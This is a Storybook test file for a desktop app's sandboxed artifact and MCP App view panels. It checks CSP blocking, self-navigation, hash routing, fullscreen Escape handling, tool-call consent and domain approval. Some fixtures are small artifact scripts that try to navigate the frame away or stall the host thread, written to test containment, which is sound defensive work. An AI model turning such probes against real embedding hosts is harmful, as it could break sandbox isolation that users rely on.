  await expect(blockedHost("cdn.jsdelivr.net")).toBe(!allowCdn);
  if (!allowCdn) await expect(results.chartLoaded).toBe(false);
}

export const EscapeAttemptsCdnOn: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: collectEscapeResults,
  render: () => renderPanel("escape.html", { "escape.html": ok("escape.html", ESCAPE_HTML) }),
  play: () => assertEscapeAttemptsFail(true),
};

export const EscapeAttemptsCdnOff: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: collectEscapeResults,
  render: () =>
    renderPanel(
      "escape.html",
      { "escape.html": ok("escape.html", ESCAPE_HTML) },
      { allowCdn: false }
    ),
  play: () => assertEscapeAttemptsFail(false),
};

// Self-navigation: CSP cannot stop a frame from navigating itself, and the new page would keep
// the same contentWindow (and so the bridge). The host must notice the second load, drop the
// frame and offer a reload instead. data: targets keep the stories offline.
const NAVIGATE_AWAY_TARGET = "data:text/html,<p>navigated</p>";
const navigateAwayHtml = (how: "location" | "link") => `<!doctype html><html><head><script>
  window.addEventListener("load", function () {
    ${
      how === "location"
        ? `location.href = ${JSON.stringify(NAVIGATE_AWAY_TARGET)};`
        : 'document.getElementById("away").click();'
    }
  });
</script></head><body><a id="away" href="${NAVIGATE_AWAY_TARGET}">away</a></body></html>`;

const assertNavigatedAway = async (canvasElement: HTMLElement) => {
  const canvas = within(canvasElement);
  await canvas.findByText(/This artifact navigated away/, undefined, { timeout: 10000 });
  await expect(canvas.queryByTestId("artifact-frame")).toBeNull();
  await expect(canvas.getByRole("button", { name: "Reload" })).toBeTruthy();
};

export const NavigateAwayLocation: Story = {
  tags: ["webkit"],
  parameters: { pixel: PIXEL_DISABLED },
  render: () =>
    renderPanel("away.html", { "away.html": ok("away.html", navigateAwayHtml("location")) }),
  play: ({ canvasElement }) => assertNavigatedAway(canvasElement),
};

export const NavigateAwayLink: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  render: () =>
    renderPanel("away.html", { "away.html": ok("away.html", navigateAwayHtml("link")) }),
  play: ({ canvasElement }) => assertNavigatedAway(canvasElement),
};

// An artifact that sets its route in its own load handler. WebKit fires the iframe's load event
// again about 100 ms later, possibly before the host bound the document's port. The document is
// still the one Xum built, so the artifact must stay open, and its bridge must still work.
const HASH_ON_LOAD_HTML = `<!doctype html><html><head><script>
  window.addEventListener("message", function (event) {
    if (event.data && event.data.xumOnLoadTest === "save") window.xum.setState({ route: location.hash });
  });
  window.addEventListener("load", function () {
    location.hash = "#/s/onload";
    parent.postMessage({ xumOnLoadTest: "hashed" }, "*");
  });
</script></head><body><p>hash on load</p></body></html>`;

// What the artifact reported, and each load of the artifact frame, in arrival order.
const hashOnLoadEvents: string[] = [];
const hashOnLoadStates: unknown[] = [];
/** WebKit fires the iframe's load event for a fragment change; Chromium fires none. */
const firesFragmentLoad = () => !navigator.userAgent.includes("Chrome/");
export const HashOnLoadStaysOpen: Story = {
  tags: ["webkit"],
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: () => {
    hashOnLoadEvents.length = 0;
    hashOnLoadStates.length = 0;
    const onMessage = (event: MessageEvent) => {
      const message = (event.data as { xumOnLoadTest?: unknown } | null)?.xumOnLoadTest;
      if (typeof message === "string") hashOnLoadEvents.push(message);
    };
    // A capturing listener on the document: load does not bubble, and the frame's first load
    // can come before the play runs.
    const onLoad = (event: Event) => {
      const target = event.target;
      if (target instanceof HTMLIFrameElement && target.dataset.testid === "artifact-frame") {
        hashOnLoadEvents.push("load");
      }
    };
    window.addEventListener("message", onMessage);
    document.addEventListener("load", onLoad, true);
    return () => {
      window.removeEventListener("message", onMessage);
      document.removeEventListener("load", onLoad, true);
    };
  },
  render: () =>
    renderPanel(
      "on-load.html",
      { "on-load.html": ok("on-load.html", HASH_ON_LOAD_HTML) },
      {
        workspaceId: `${WORKSPACE_ID}-on-load`,
        onSetState: (input) => hashOnLoadStates.push(input.state),
      }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = await canvas.findByTestId("artifact-frame");
    if (!(frame instanceof HTMLIFrameElement)) throw new Error("Story bug: no artifact iframe");
    const notice = () => canvas.queryByText(/This artifact navigated away/);
    // The frame's first load, then (WebKit only) the extra load of the route change.
    const loadsToWaitFor = firesFragmentLoad() ? 2 : 1;
    const routeChangeLoaded = () =>
      hashOnLoadEvents.includes("hashed") &&
      hashOnLoadEvents.filter((event) => event === "load").length >= loadsToWaitFor;
    // Those loads, or the notice that closed the frame at one of them.
    await waitFor(() => expect(routeChangeLoaded() || notice() != null).toBe(true), {
      timeout: 10000,
    });
    await expect(notice()).toBeNull();
    frame.contentWindow?.postMessage({ xumOnLoadTest: "save" }, "*");
    await waitFor(() => expect(hashOnLoadStates.length > 0 || notice() != null).toBe(true), {
      timeout: 10000,
    });
    await expect(notice()).toBeNull();
    await expect(canvas.getByTestId("artifact-frame")).toBe(frame);
    await expect(hashOnLoadStates).toEqual([{ route: "#/s/onload" }]);
  },
};

// A hash router (superblink's map nodes set location.hash). WebKit fires the iframe's load event
// again for every fragment change and history traversal. Chromium does for history.back() only
// when it returns to the srcdoc's own first entry. The document is still the one Xum built, so the
// artifact must stay open with its bridge. The play starts the routes once it listens for the
// frame's loads, and asks for the save after the last one, which both engines fire.
const HASH_ROUTER_HTML = `<!doctype html><html><head><script>
  // Each step waits for the last one's events, and for WebKit's load about 100 ms after them.
  function later(step) { setTimeout(step, 500); }
  window.addEventListener("message", function (event) {
    var test = event.data && event.data.xumRouteTest;
    if (test === "save") window.xum.setState({ route: location.hash });
    if (test !== "go") return;
    location.hash = "#/s/gamma";
    later(function () {
      history.back();
      later(function () {
        history.pushState(null, "", "about:srcdoc#/p");
        parent.postMessage({ xumRouteTest: "back" }, "*");
        // A task later, so the story sees "back" before the traversal's load.
        setTimeout(function () { history.back(); }, 50);
      });
    });
  });
  window.addEventListener("load", function () {
    parent.postMessage({ xumRouteTest: "ready" }, "*");
  });
</script></head><body><p>hash router</p></body></html>`;

// Route messages from the artifact and the frame's loads, in arrival order.
const routeEvents: string[] = [];
const routeStates: unknown[] = [];
export const HashRouterStaysOpen: Story = {
  tags: ["webkit"],
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: () => {
    routeEvents.length = 0;
    routeStates.length = 0;
    const handler = (event: MessageEvent) => {
      const message = (event.data as { xumRouteTest?: unknown } | null)?.xumRouteTest;
      if (typeof message === "string") routeEvents.push(message);
    };
    window.addEventListener("message", handler);
    return () => window.removeEventListener("message", handler);
  },
  render: () =>
    renderPanel(
      "router.html",
      { "router.html": ok("router.html", HASH_ROUTER_HTML) },
      {
        workspaceId: `${WORKSPACE_ID}-router`,
        onSetState: (input) => routeStates.push(input.state),
      }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = await canvas.findByTestId("artifact-frame");
    if (!(frame instanceof HTMLIFrameElement)) throw new Error("Story bug: no artifact iframe");
    frame.addEventListener("load", () => routeEvents.push("load"));
    await waitFor(() => expect(routeEvents).toContain("ready"));
    frame.contentWindow?.postMessage({ xumRouteTest: "go" }, "*");
    const notice = () => canvas.queryByText(/This artifact navigated away/);
    const loadedAfterBack = () => {
      const back = routeEvents.indexOf("back");
      return back !== -1 && routeEvents.includes("load", back);
    };
    // The load that follows history.back(), or the notice that closed the frame before it.
    await waitFor(() => expect(loadedAfterBack() || notice() != null).toBe(true), {
      timeout: 10000,
    });
    frame.contentWindow?.postMessage({ xumRouteTest: "save" }, "*");
    await waitFor(() => expect(routeStates.length > 0 || notice() != null).toBe(true), {
      timeout: 10000,
    });
    await expect(notice()).toBeNull();
    await expect(canvas.getByTestId("artifact-frame")).toBe(frame);
    // Back on the srcdoc's own entry, which has no fragment.
    await expect(routeStates).toEqual([{ route: "" }]);
  },
};

// The frame forwards Escape over the bridge, so Escape pressed inside a fullscreen HTML
// artifact exits fullscreen. Fullscreen keeps the frame loaded, so the artifact cannot press
// Escape on load: it synthesizes the key press when the story asks, and reports it.
const BRIDGE_HTML = `<!doctype html><html><head><script>
  window.addEventListener("message", function (event) {
    if (!event.data || event.data.xumBridgeTest !== "press-escape") return;
    window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
    parent.postMessage({ xumBridgeTest: "sent-escape" }, "*");
  });
  window.addEventListener("load", function () {
    parent.postMessage({ xumBridgeTest: "ready" }, "*");
  });
</script></head><body><p>bridge test</p></body></html>`;

const bridgeMessages: string[] = [];
export const BridgeEscapeExitsFullscreen: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: () => {
    bridgeMessages.length = 0;
    const handler = (event: MessageEvent) => {
      const message = (event.data as { xumBridgeTest?: unknown } | null)?.xumBridgeTest;
      if (typeof message === "string") bridgeMessages.push(message);
    };
    window.addEventListener("message", handler);
    return () => window.removeEventListener("message", handler);
  },
  // Own workspace: annotate mode is kept per workspace, and an earlier story leaves it on in
  // the shared one, where the frame's Escape would only leave annotate mode.
  render: () =>
    renderPanel(
      "bridge.html",
      { "bridge.html": ok("bridge.html", BRIDGE_HTML) },
      { workspaceId: `${WORKSPACE_ID}-bridge` }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = await canvas.findByTestId("artifact-frame");
    if (!(frame instanceof HTMLIFrameElement)) throw new Error("Story bug: no artifact iframe");
    await waitFor(() => expect(bridgeMessages).toContain("ready"));
    await userEvent.click(canvas.getByRole("button", { name: "Fullscreen" }));
    await waitFor(() =>
      // A modal dialog in a narrow window, a region in a wide one: only fullscreen labels it.
      expect(
        canvasElement.ownerDocument.querySelector('[data-testid="artifacts-panel"][aria-label]')
      ).not.toBeNull()
    );
    // Fullscreen keeps the same frame: entering it must not reload the artifact.
    await expect(canvas.getByTestId("artifact-frame")).toBe(frame);
    await expect(bridgeMessages.filter((message) => message === "ready")).toHaveLength(1);

    frame.contentWindow?.postMessage({ xumBridgeTest: "press-escape" }, "*");
    await waitFor(() => expect(bridgeMessages).toContain("sent-escape"), { timeout: 10000 });
    // The host must leave fullscreen.
    await waitFor(() =>
      expect(
        canvasElement.ownerDocument.querySelector('[data-testid="artifacts-panel"][aria-label]')
      ).toBeNull()
    );
  },
};

// Fullscreen has no focus trap, so when the viewer is swapped out from under a focused control
// (here a selection change; in the app also a poll that finds a rewritten file), focus would fall
// to <body> and Escape would miss the panel. A real browser is needed: happy-dom holds
// MutationObserver callbacks through a WeakRef, so long-lived observers die on GC there.
const SWAP_WORKSPACE_ID = `${WORKSPACE_ID}-fullscreen-swap`;
export const FullscreenKeepsFocusWhenViewerSwaps: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  render: () =>
    renderPanel(
      "tree.json",
      {
        "tree.json": ok("tree.json", '{"runs":[1,2]}'),
        "notes.txt": ok("notes.txt", "notes"),
      },
      { workspaceId: SWAP_WORKSPACE_ID }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await canvas.findByRole("button", { name: /^runs:/ });
    await userEvent.click(canvas.getByRole("button", { name: "Fullscreen" }));
    // A modal dialog in a narrow window, a region in a wide one: both carry the label.
    const dialog = await canvas.findByLabelText("Artifact tree.json");
    const toggle = within(dialog).getByRole("button", { name: /^runs:/ });
    toggle.focus();
    await expect(toggle).toHaveFocus();

    writeArtifactSelection(SWAP_WORKSPACE_ID, { scope: "artifact", path: "notes.txt" });
    await waitFor(() => expect(toggle.isConnected).toBe(false));
    await waitFor(() => expect(dialog).toHaveFocus());
    await userEvent.keyboard("{Escape}");
    await waitFor(() => expect(canvas.queryByLabelText("Artifact tree.json")).toBeNull());
  },
};

// MCP Apps view (mcp-apps experiment) in its app tab (no longer in Artifacts): a fake server
// view implementing the spec handshake.
// The frame is opaque-origin, so the play test reads progress from the heights the view
// reports: 321px only after initialize -> initialized -> tool-input -> tool-result, then
// 333px once its own tools/call round trip (behind the consent strip) succeeded.
const MCP_APP_TOOL_CALL_ID = "call-weather-1";
const MCP_APP_VIEW_HTML = `<!doctype html>
<html>
<head>
<style>
  body { font-family: system-ui, sans-serif; margin: 0; padding: 16px; color: #0f172a; }
  h1 { font-size: 16px; margin: 0 0 8px; }
  li { font-size: 13px; }
</style>
</head>
<body>
  <h1>Weather view</h1>
  <ul id="log"></ul>
  <script>
    const seen = {};
    let nextId = 1;
    const pending = new Map();
    const log = (text) => {
      const li = document.createElement("li");
      li.textContent = text;
      document.getElementById("log").appendChild(li);
    };
    const send = (message) => window.parent.postMessage(message, "*");
    const request = (method, params) =>
      new Promise((resolve, reject) => {
        const id = nextId++;
        pending.set(id, { resolve, reject });
        send({ jsonrpc: "2.0", id, method, params });
      });
    const notify = (method, params) => send({ jsonrpc: "2.0", method, params });
    const maybeReady = () => {
      if (!(seen.init && seen.input && seen.result) || seen.sized) return;
      seen.sized = true;
      notify("ui/notifications/size-changed", { width: 400, height: 321 });
      request("tools/call", { name: "get_forecast", arguments: { city: "Berlin" } }).then(
        (result) => {
          log("Forecast: " + result.content[0].text);
          notify("ui/notifications/size-changed", { width: 400, height: 333 });
        },
        (error) => log("tools/call failed: " + error.message)
      );
    };
    window.addEventListener("message", (event) => {
      const message = event.data;
      if (message.id !== undefined && pending.has(message.id)) {
        const entry = pending.get(message.id);
        pending.delete(message.id);
        if (message.error) entry.reject(message.error);
        else entry.resolve(message.result);
        return;
      }
      if (message.method === "ui/resource-teardown") {
        send({ jsonrpc: "2.0", id: message.id, result: {} });
      } else if (message.method === "ui/notifications/tool-input") {
        seen.input = true;
        log("Input: " + JSON.stringify(message.params.arguments));
      } else if (message.method === "ui/notifications/tool-result") {
        seen.result = true;
        log("Result: " + message.params.content[0].text);
      }
      maybeReady();
    });
    request("ui/initialize", {
      protocolVersion: "2026-01-26",
      appInfo: { name: "weather-view", version: "1.0.0" },
      appCapabilities: {},
    }).then((result) => {
      seen.init = true;
      log("Host theme: " + result.hostContext.theme);
      notify("ui/notifications/initialized", {});
      maybeReady();
    });
  </script>
</body>
</html>`;

/**
 * MCP App views report platform "desktop" only with the preload bridge. Storybook has none, so
 * these stories stand one in and restore the original afterwards.
 */
function DesktopApiStub(props: { children: ReactNode }) {
  const originalApiRef = useRef(window.api);
  window.api = {
    platform: "linux",
    versions: { node: "20.0.0", chrome: "120.0.0", electron: "28.0.0" },
    getIsRosetta: () => Promise.resolve(false),
  };
  useEffect(() => {
    const savedApi = originalApiRef.current;
    return () => {
      window.api = savedApi;
    };
  }, []);
  return <>{props.children}</>;
}

function renderMcpAppView(
  html: string = MCP_APP_VIEW_HTML,
  // A non-https host is never granted, so it is listed as not granted.
  csp: McpAppView["csp"] = { resourceDomains: ["http://tiles.example.com"] },
  approveViewDomainsError?: string
) {
  openMcpAppViewTab(WORKSPACE_ID, {
    toolCallId: MCP_APP_TOOL_CALL_ID,
    serverName: "weather",
    resourceUri: "ui://weather/view.html",
    toolName: "show_weather",
    label: "Show weather",
    arguments: { city: "Berlin" },
    cancelled: false,
    failed: false,
  });
  return (
    <APIProvider
      client={createMockORPCClient({
        artifacts: { listing: listingFor(FILES), files: FILES },
        mcpApps: {
          views: {
            [MCP_APP_TOOL_CALL_ID]: {
              html,
              csp,
              prefersBorder: null,
              resultAvailable: true,
              result: { content: [{ type: "text", text: "Berlin: 18°C, light rain" }] },
              approvalProjectPath: "/repo",
              invocation: {
                serverName: "weather",
                toolName: "show_weather",
                arguments: { city: "Berlin" },
              },
            },
          },
          // get_forecast is visible to the model too: the first call needs the user's consent.
          callTool: (input) =>
            input.consented
              ? { status: "ok", result: { content: [{ type: "text", text: "Sunny tomorrow" }] } }
              : { status: "consent_required" },
          approveViewDomainsError,
        },
      })}
    >
      <DesktopApiStub>
        <div className="bg-background flex h-screen justify-end">
          <div className="bg-sidebar border-border-light h-full w-full max-w-[440px] border-l">
            <AppViewTabPanel
              workspaceId={WORKSPACE_ID}
              toolCallId={MCP_APP_TOOL_CALL_ID}
              onClose={() => undefined}
            />
          </div>
        </div>
      </DesktopApiStub>
    </APIProvider>
  );
}

const playMcpAppView = async (canvasElement: HTMLElement) => {
  const canvas = within(canvasElement);
  const frame = await canvas.findByTestId("mcp-app-frame");
  await expect(frame.getAttribute("sandbox")).toBe("allow-scripts");
  await canvas.findByText(/Not granted to this view: http:\/\/tiles\.example\.com/);
  await waitFor(() => expect(frame.style.height).toBe("321px"), { timeout: 5000 });
  const strip = await canvas.findByRole("alert");
  await expect(strip.textContent).toContain("Allow get_forecast from weather?");
  // Allow arms shortly after the strip appears (confirmArming.ts).
  const allow = within(strip).getByRole("button", { name: "Allow" });
  await waitFor(() => expect(allow).toBeEnabled(), { timeout: 5000 });
  await userEvent.click(allow);
  await waitFor(() => expect(frame.style.height).toBe("333px"), { timeout: 5000 });
};

export const McpAppViewLaptop: Story = {
  ...LAPTOP,
  render: () => renderMcpAppView(),
  play: ({ canvasElement }) => playMcpAppView(canvasElement),
};
export const McpAppViewPhone: Story = {
  ...PHONE,
  render: () => renderMcpAppView(),
  play: ({ canvasElement }) => playMcpAppView(canvasElement),
};

/**
 * #6165: Maximize pins the app tab over the whole window (the spec's fullscreen), with the same
 * frame (no reload), and Restore returns it to the sidebar. Play only (shared Pixel cap).
 */
export const McpAppViewMaximized: Story = {
  ...LAPTOP,
  render: () => renderMcpAppView(),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = await canvas.findByTestId("mcp-app-frame");
    const panel = canvas.getByTestId("app-view-tab-panel");
    const sidebarWidth = panel.getBoundingClientRect().width;
    await userEvent.click(canvas.getByRole("button", { name: "Maximize view" }));
    await waitFor(() => expect(panel.getBoundingClientRect().width).toBe(window.innerWidth));
    await expect(canvas.getByTestId("mcp-app-frame")).toBe(frame);
    await userEvent.click(canvas.getByRole("button", { name: "Restore view" }));
    await waitFor(() => expect(panel.getBoundingClientRect().width).toBe(sidebarWidth));
    await expect(canvas.getByTestId("mcp-app-frame")).toBe(frame);
  },
};

// A tab whose view failed to load offers Reload. The mock has no view for the call at first (the
// load fails); the play adds it and presses Reload, which remounts the frame.
const RELOAD_TOOL_CALL_ID = "call-weather-reload";
const reloadViews: Record<string, McpAppView> = {};
function renderMcpAppViewReload() {
  delete reloadViews[RELOAD_TOOL_CALL_ID];
  openMcpAppViewTab(WORKSPACE_ID, {
    toolCallId: RELOAD_TOOL_CALL_ID,
    serverName: "weather",
    resourceUri: "ui://weather/view.html",
    toolName: "show_weather",
    label: "Show weather",
    arguments: { city: "Berlin" },
    cancelled: false,
    failed: false,
  });
  return (
    <APIProvider client={createMockORPCClient({ mcpApps: { views: reloadViews } })}>
      {/* Pinned to a phone's sidebar width: the test runner plays at desktop size. */}
      <div data-testid="phone-width" className="bg-sidebar h-screen" style={{ width: 358 }}>
        <AppViewTabPanel
          workspaceId={WORKSPACE_ID}
          toolCallId={RELOAD_TOOL_CALL_ID}
          onClose={() => undefined}
        />
      </div>
    </APIProvider>
  );
}
/** Failed load, then Reload: Play only (the stack adds no Pixel snapshots, shared cap). */
export const McpAppViewReloadPhone: Story = {
  ...PHONE,
  render: () => renderMcpAppViewReload(),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await canvas.findByText(/No view for call-weather-reload/);
    const reload = canvas.getByRole("button", { name: "Reload" });
    // The button stays inside the narrow tab.
    const tab = canvas.getByTestId("phone-width").getBoundingClientRect();
    await expect(reload.getBoundingClientRect().right).toBeLessThanOrEqual(tab.right);
    reloadViews[RELOAD_TOOL_CALL_ID] = {
      html: "<p>Berlin</p>",
      csp: {},
      prefersBorder: null,
      resultAvailable: true,
      result: { content: [{ type: "text", text: "Berlin: 18°C" }] },
      approvalProjectPath: "/repo",
      invocation: null,
    };
    await userEvent.click(reload);
    await canvas.findByTestId("mcp-app-frame");
  },
};

// A view that declares https domains asks once per server; until then it runs on the base policy.
const DOMAINS_CSP = {
  connectDomains: ["https://api.example.com"],
  resourceDomains: ["https://cdn.example.com"],
};
/** The domains strip: the alert that lists the declared hosts (the tool-consent strip does not). */
const findDomainsStrip = (canvasElement: HTMLElement) =>
  waitFor(() => {
    const strip = within(canvasElement)
      .getAllByRole("alert")
      .find((alert) => alert.textContent?.includes("api.example.com"));
    if (strip == null) throw new Error("no domains strip");
    return strip;
  });
const playDomainsStrip = async (canvasElement: HTMLElement) => {
  const strip = await findDomainsStrip(canvasElement);
  // Both declared hosts are asked for, and nothing is granted before the user allows them.
  await expect(strip.textContent).toContain("cdn.example.com");
  const frame = within(canvasElement).getByTestId("mcp-app-frame");
  await expect(frame.getAttribute("srcdoc")).not.toContain("https://api.example.com");
  await expect(within(strip).getByRole("button", { name: "Not now" })).toBeVisible();
};
export const McpAppViewDomainsLaptop: Story = {
  globals: { viewport: { value: "laptop1200", isRotated: false } },
  // Dark only: both widths are captured, and the strip uses shared theme tokens (Pixel budget).
  // Play only: the stack adds no Pixel snapshots (shared cap).
  parameters: { pixel: PIXEL_DISABLED },
  render: () => renderMcpAppView(MCP_APP_VIEW_HTML, DOMAINS_CSP),
  play: ({ canvasElement }) => playDomainsStrip(canvasElement),
};
export const McpAppViewDomainsPhone: Story = {
  globals: { viewport: { value: "phone390", isRotated: false } },
  // Dark only: both widths are captured, and the strip uses shared theme tokens (Pixel budget).
  // Play only: the stack adds no Pixel snapshots (shared cap).
  parameters: { pixel: PIXEL_DISABLED },
  render: () => renderMcpAppView(MCP_APP_VIEW_HTML, DOMAINS_CSP),
  play: ({ canvasElement }) => playDomainsStrip(canvasElement),
};

// Allow widens the frame's policy to exactly the approved hosts and retires the strip.
export const McpAppViewDomainsAllow: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  render: () => renderMcpAppView(MCP_APP_VIEW_HTML, DOMAINS_CSP),
  play: async ({ canvasElement }) => {
    const strip = await findDomainsStrip(canvasElement);
    const allow = within(strip).getByRole("button", { name: "Allow" });
    await waitFor(() => expect(allow).toBeEnabled(), { timeout: 5000 });
    await userEvent.click(allow);
    await waitFor(async () => {
      const csp = within(canvasElement).getByTestId("mcp-app-frame").getAttribute("srcdoc") ?? "";
      await expect(csp).toContain("connect-src https://api.example.com");
      await expect(csp).toContain("https://cdn.example.com");
    });
    await expect(strip.isConnected).toBe(false);
  },
};

// A failed Allow keeps the strip with its error, so Allow can retry (phone width: the error and
// both buttons fit).
export const McpAppViewDomainsAllowFailsPhone: Story = {
  globals: { viewport: { value: "phone390", isRotated: false } },
  parameters: { pixel: PIXEL_DISABLED },
  // The test-runner ignores viewport globals, so the wrapper keeps the play at phone width.
  render: () => (
    <div style={{ width: 375, maxWidth: "100%", height: "100%" }}>
      {renderMcpAppView(MCP_APP_VIEW_HTML, DOMAINS_CSP, "Could not write the project config")}
    </div>
  ),
  play: async ({ canvasElement }) => {
    const strip = await findDomainsStrip(canvasElement);
    const allow = within(strip).getByRole("button", { name: "Allow" });
    await waitFor(() => expect(allow).toBeEnabled(), { timeout: 5000 });
    await userEvent.click(allow);
    await within(canvasElement).findByText(/Could not allow the domains: Could not write/);
    await waitFor(() => expect(allow).toBeEnabled());
    await expect(within(strip).getByRole("button", { name: "Not now" })).toBeEnabled();
    const csp = within(canvasElement).getByTestId("mcp-app-frame").getAttribute("srcdoc") ?? "";
    await expect(csp).not.toContain("https://api.example.com");
    // The strip and its buttons fit the phone width.
    await expect(strip.getBoundingClientRect().right).toBeLessThanOrEqual(375);
    await expect(strip.scrollWidth).toBeLessThanOrEqual(strip.clientWidth);
    await expect(allow.getBoundingClientRect().right).toBeLessThanOrEqual(375);
  },
};

// An MCP view that navigates itself away loses its host: no more messages either way.
export const McpAppViewNavigateAway: Story = {
  parameters: { pixel: PIXEL_DISABLED },
  render: () => renderMcpAppView(navigateAwayHtml("location")),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await canvas.findByText(/This artifact navigated away/, undefined, { timeout: 10000 });
    await expect(canvas.queryByTestId("mcp-app-frame")).toBeNull();
  },
};

// Xum's own thread is blocked for 6 s right after a check. WebKit runs the frame on that thread,
// so the document cannot answer meanwhile, and WebKit then ran the overdue deadline before the
// document's answer: a live artifact closed. A deadline that fires late only extends the check
// (frameDocumentChannel.ts). The play blocks the thread in a load listener that runs after the
// host's own, which sent the check.
const HOST_FREEZE_MS = 6000;
const HOST_FREEZE_HTML = `<!doctype html><html><head><script>
  window.addEventListener("message", function (event) {
    var test = event.data && event.data.xumFreezeTest;
    if (test === "save") window.xum.setState({ saved: true });
    if (test !== "go") return;
    // A traversal to the srcdoc's own first entry: both engines fire the iframe's load for it.
    history.pushState(null, "", "about:srcdoc#/p");
    setTimeout(function () { history.back(); }, 50);
  });
  window.addEventListener("load", function () {
    parent.postMessage({ xumFreezeTest: "ready" }, "*");
  });
</script></head><body><p>host freeze</p></body></html>`;

const freezeEvents: string[] = [];
const freezeStates: unknown[] = [];
export const HostFreezeKeepsArtifactOpen: Story = {
  tags: ["webkit"],
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: () => {
    freezeEvents.length = 0;
    freezeStates.length = 0;
    const handler = (event: MessageEvent) => {
      const message = (event.data as { xumFreezeTest?: unknown } | null)?.xumFreezeTest;
      if (typeof message === "string") freezeEvents.push(message);
    };
    window.addEventListener("message", handler);
    return () => window.removeEventListener("message", handler);
  },
  render: () =>
    renderPanel(
      "freeze.html",
      { "freeze.html": ok("freeze.html", HOST_FREEZE_HTML) },
      {
        workspaceId: `${WORKSPACE_ID}-freeze`,
        onSetState: (input) => freezeStates.push(input.state),
      }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = await canvas.findByTestId("artifact-frame");
    if (!(frame instanceof HTMLIFrameElement)) throw new Error("Story bug: no artifact iframe");
    await waitFor(() => expect(freezeEvents).toContain("ready"));
    let froze = false;
    frame.addEventListener("load", () => {
      if (froze) return;
      froze = true;
      const end = performance.now() + HOST_FREEZE_MS;
      while (performance.now() < end) {
        // The app's thread is blocked, as by a long render or a stalled main process call.
      }
      frame.contentWindow?.postMessage({ xumFreezeTest: "save" }, "*");
    });
    frame.contentWindow?.postMessage({ xumFreezeTest: "go" }, "*");
    const notice = () => canvas.queryByText(/This artifact navigated away/);
    // The save after the freeze, or the notice that closed the frame instead.
    await waitFor(() => expect(freezeStates.length > 0 || notice() != null).toBe(true), {
      timeout: 20000,
    });
    await expect(notice()).toBeNull();
    await expect(canvas.getByTestId("artifact-frame")).toBe(frame);
    await expect(freezeStates).toEqual([{ saved: true }]);
  },
};

// An artifact that keeps the thread busy with chained tasks after a route change. WebKit runs the
// frame on Xum's thread and fires a load for the change. The artifact answers the host's check two
// of its tasks later, and its answer reaches the host one task after that. The deadline timer
// fires at a task boundary, 100 ms after it is due, with the answer still on its way: not late
// enough to show the block by itself. The heartbeat saw the blocks, so the check gets one more
// deadline (frameDocumentChannel.ts). The tasks take 2.55 s, not 2.5 s: at 2.5 s the deadline
// falls on the boundary itself, and which of the two runs first varies. Chromium fires no load
// for a hash change, so only the WebKit run checks this story.
const CHAINED_TASK_MS = 2550;
const CHAINED_TASKS = 5;
const CHAINED_TASKS_HTML = `<!doctype html><html><head><script>
  function busy(ms) { var end = Date.now() + ms; while (Date.now() < end) {} }
  window.addEventListener("message", function (event) {
    var test = event.data && event.data.xumChainTest;
    if (test === "save") window.xum.setState({ route: location.hash });
    if (test !== "go") return;
    window.addEventListener("hashchange", function () {
      var left = ${CHAINED_TASKS};
      (function task() {
        busy(${CHAINED_TASK_MS});
        if (--left > 0) setTimeout(task, 0);
        else parent.postMessage({ xumChainTest: "done" }, "*");
      })();
    }, { once: true });
    location.hash = "#/s/chain";
  });
  window.addEventListener("load", function () {
    parent.postMessage({ xumChainTest: "ready" }, "*");
  });
</script></head><body><p>chained tasks</p></body></html>`;

const chainEvents: string[] = [];
const chainStates: unknown[] = [];
export const ChainedTasksKeepArtifactOpen: Story = {
  tags: ["webkit", "!test"],
  parameters: { pixel: PIXEL_DISABLED },
  beforeEach: () => {
    chainEvents.length = 0;
    chainStates.length = 0;
    const handler = (event: MessageEvent) => {
      const message = (event.data as { xumChainTest?: unknown } | null)?.xumChainTest;
      if (typeof message === "string") chainEvents.push(message);
    };
    window.addEventListener("message", handler);
    return () => window.removeEventListener("message", handler);
  },
  render: () =>
    renderPanel(
      "chain.html",
      { "chain.html": ok("chain.html", CHAINED_TASKS_HTML) },
      {
        workspaceId: `${WORKSPACE_ID}-chain`,
        onSetState: (input) => chainStates.push(input.state),
      }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = await canvas.findByTestId("artifact-frame");
    if (!(frame instanceof HTMLIFrameElement)) throw new Error("Story bug: no artifact iframe");
    await waitFor(() => expect(chainEvents).toContain("ready"));
    frame.contentWindow?.postMessage({ xumChainTest: "go" }, "*");
    const notice = () => canvas.queryByText(/This artifact navigated away/);
    // The end of the chain, or the notice that closed the frame during it.
    await waitFor(() => expect(chainEvents.includes("done") || notice() != null).toBe(true), {
      timeout: 25000,
    });
    await expect(notice()).toBeNull();
    frame.contentWindow?.postMessage({ xumChainTest: "save" }, "*");
    await waitFor(() => expect(chainStates.length > 0 || notice() != null).toBe(true), {
      timeout: 10000,
    });
    await expect(notice()).toBeNull();
    await expect(canvas.getByTestId("artifact-frame")).toBe(frame);
    await expect(chainStates).toEqual([{ route: "#/s/chain" }]);
  },
};
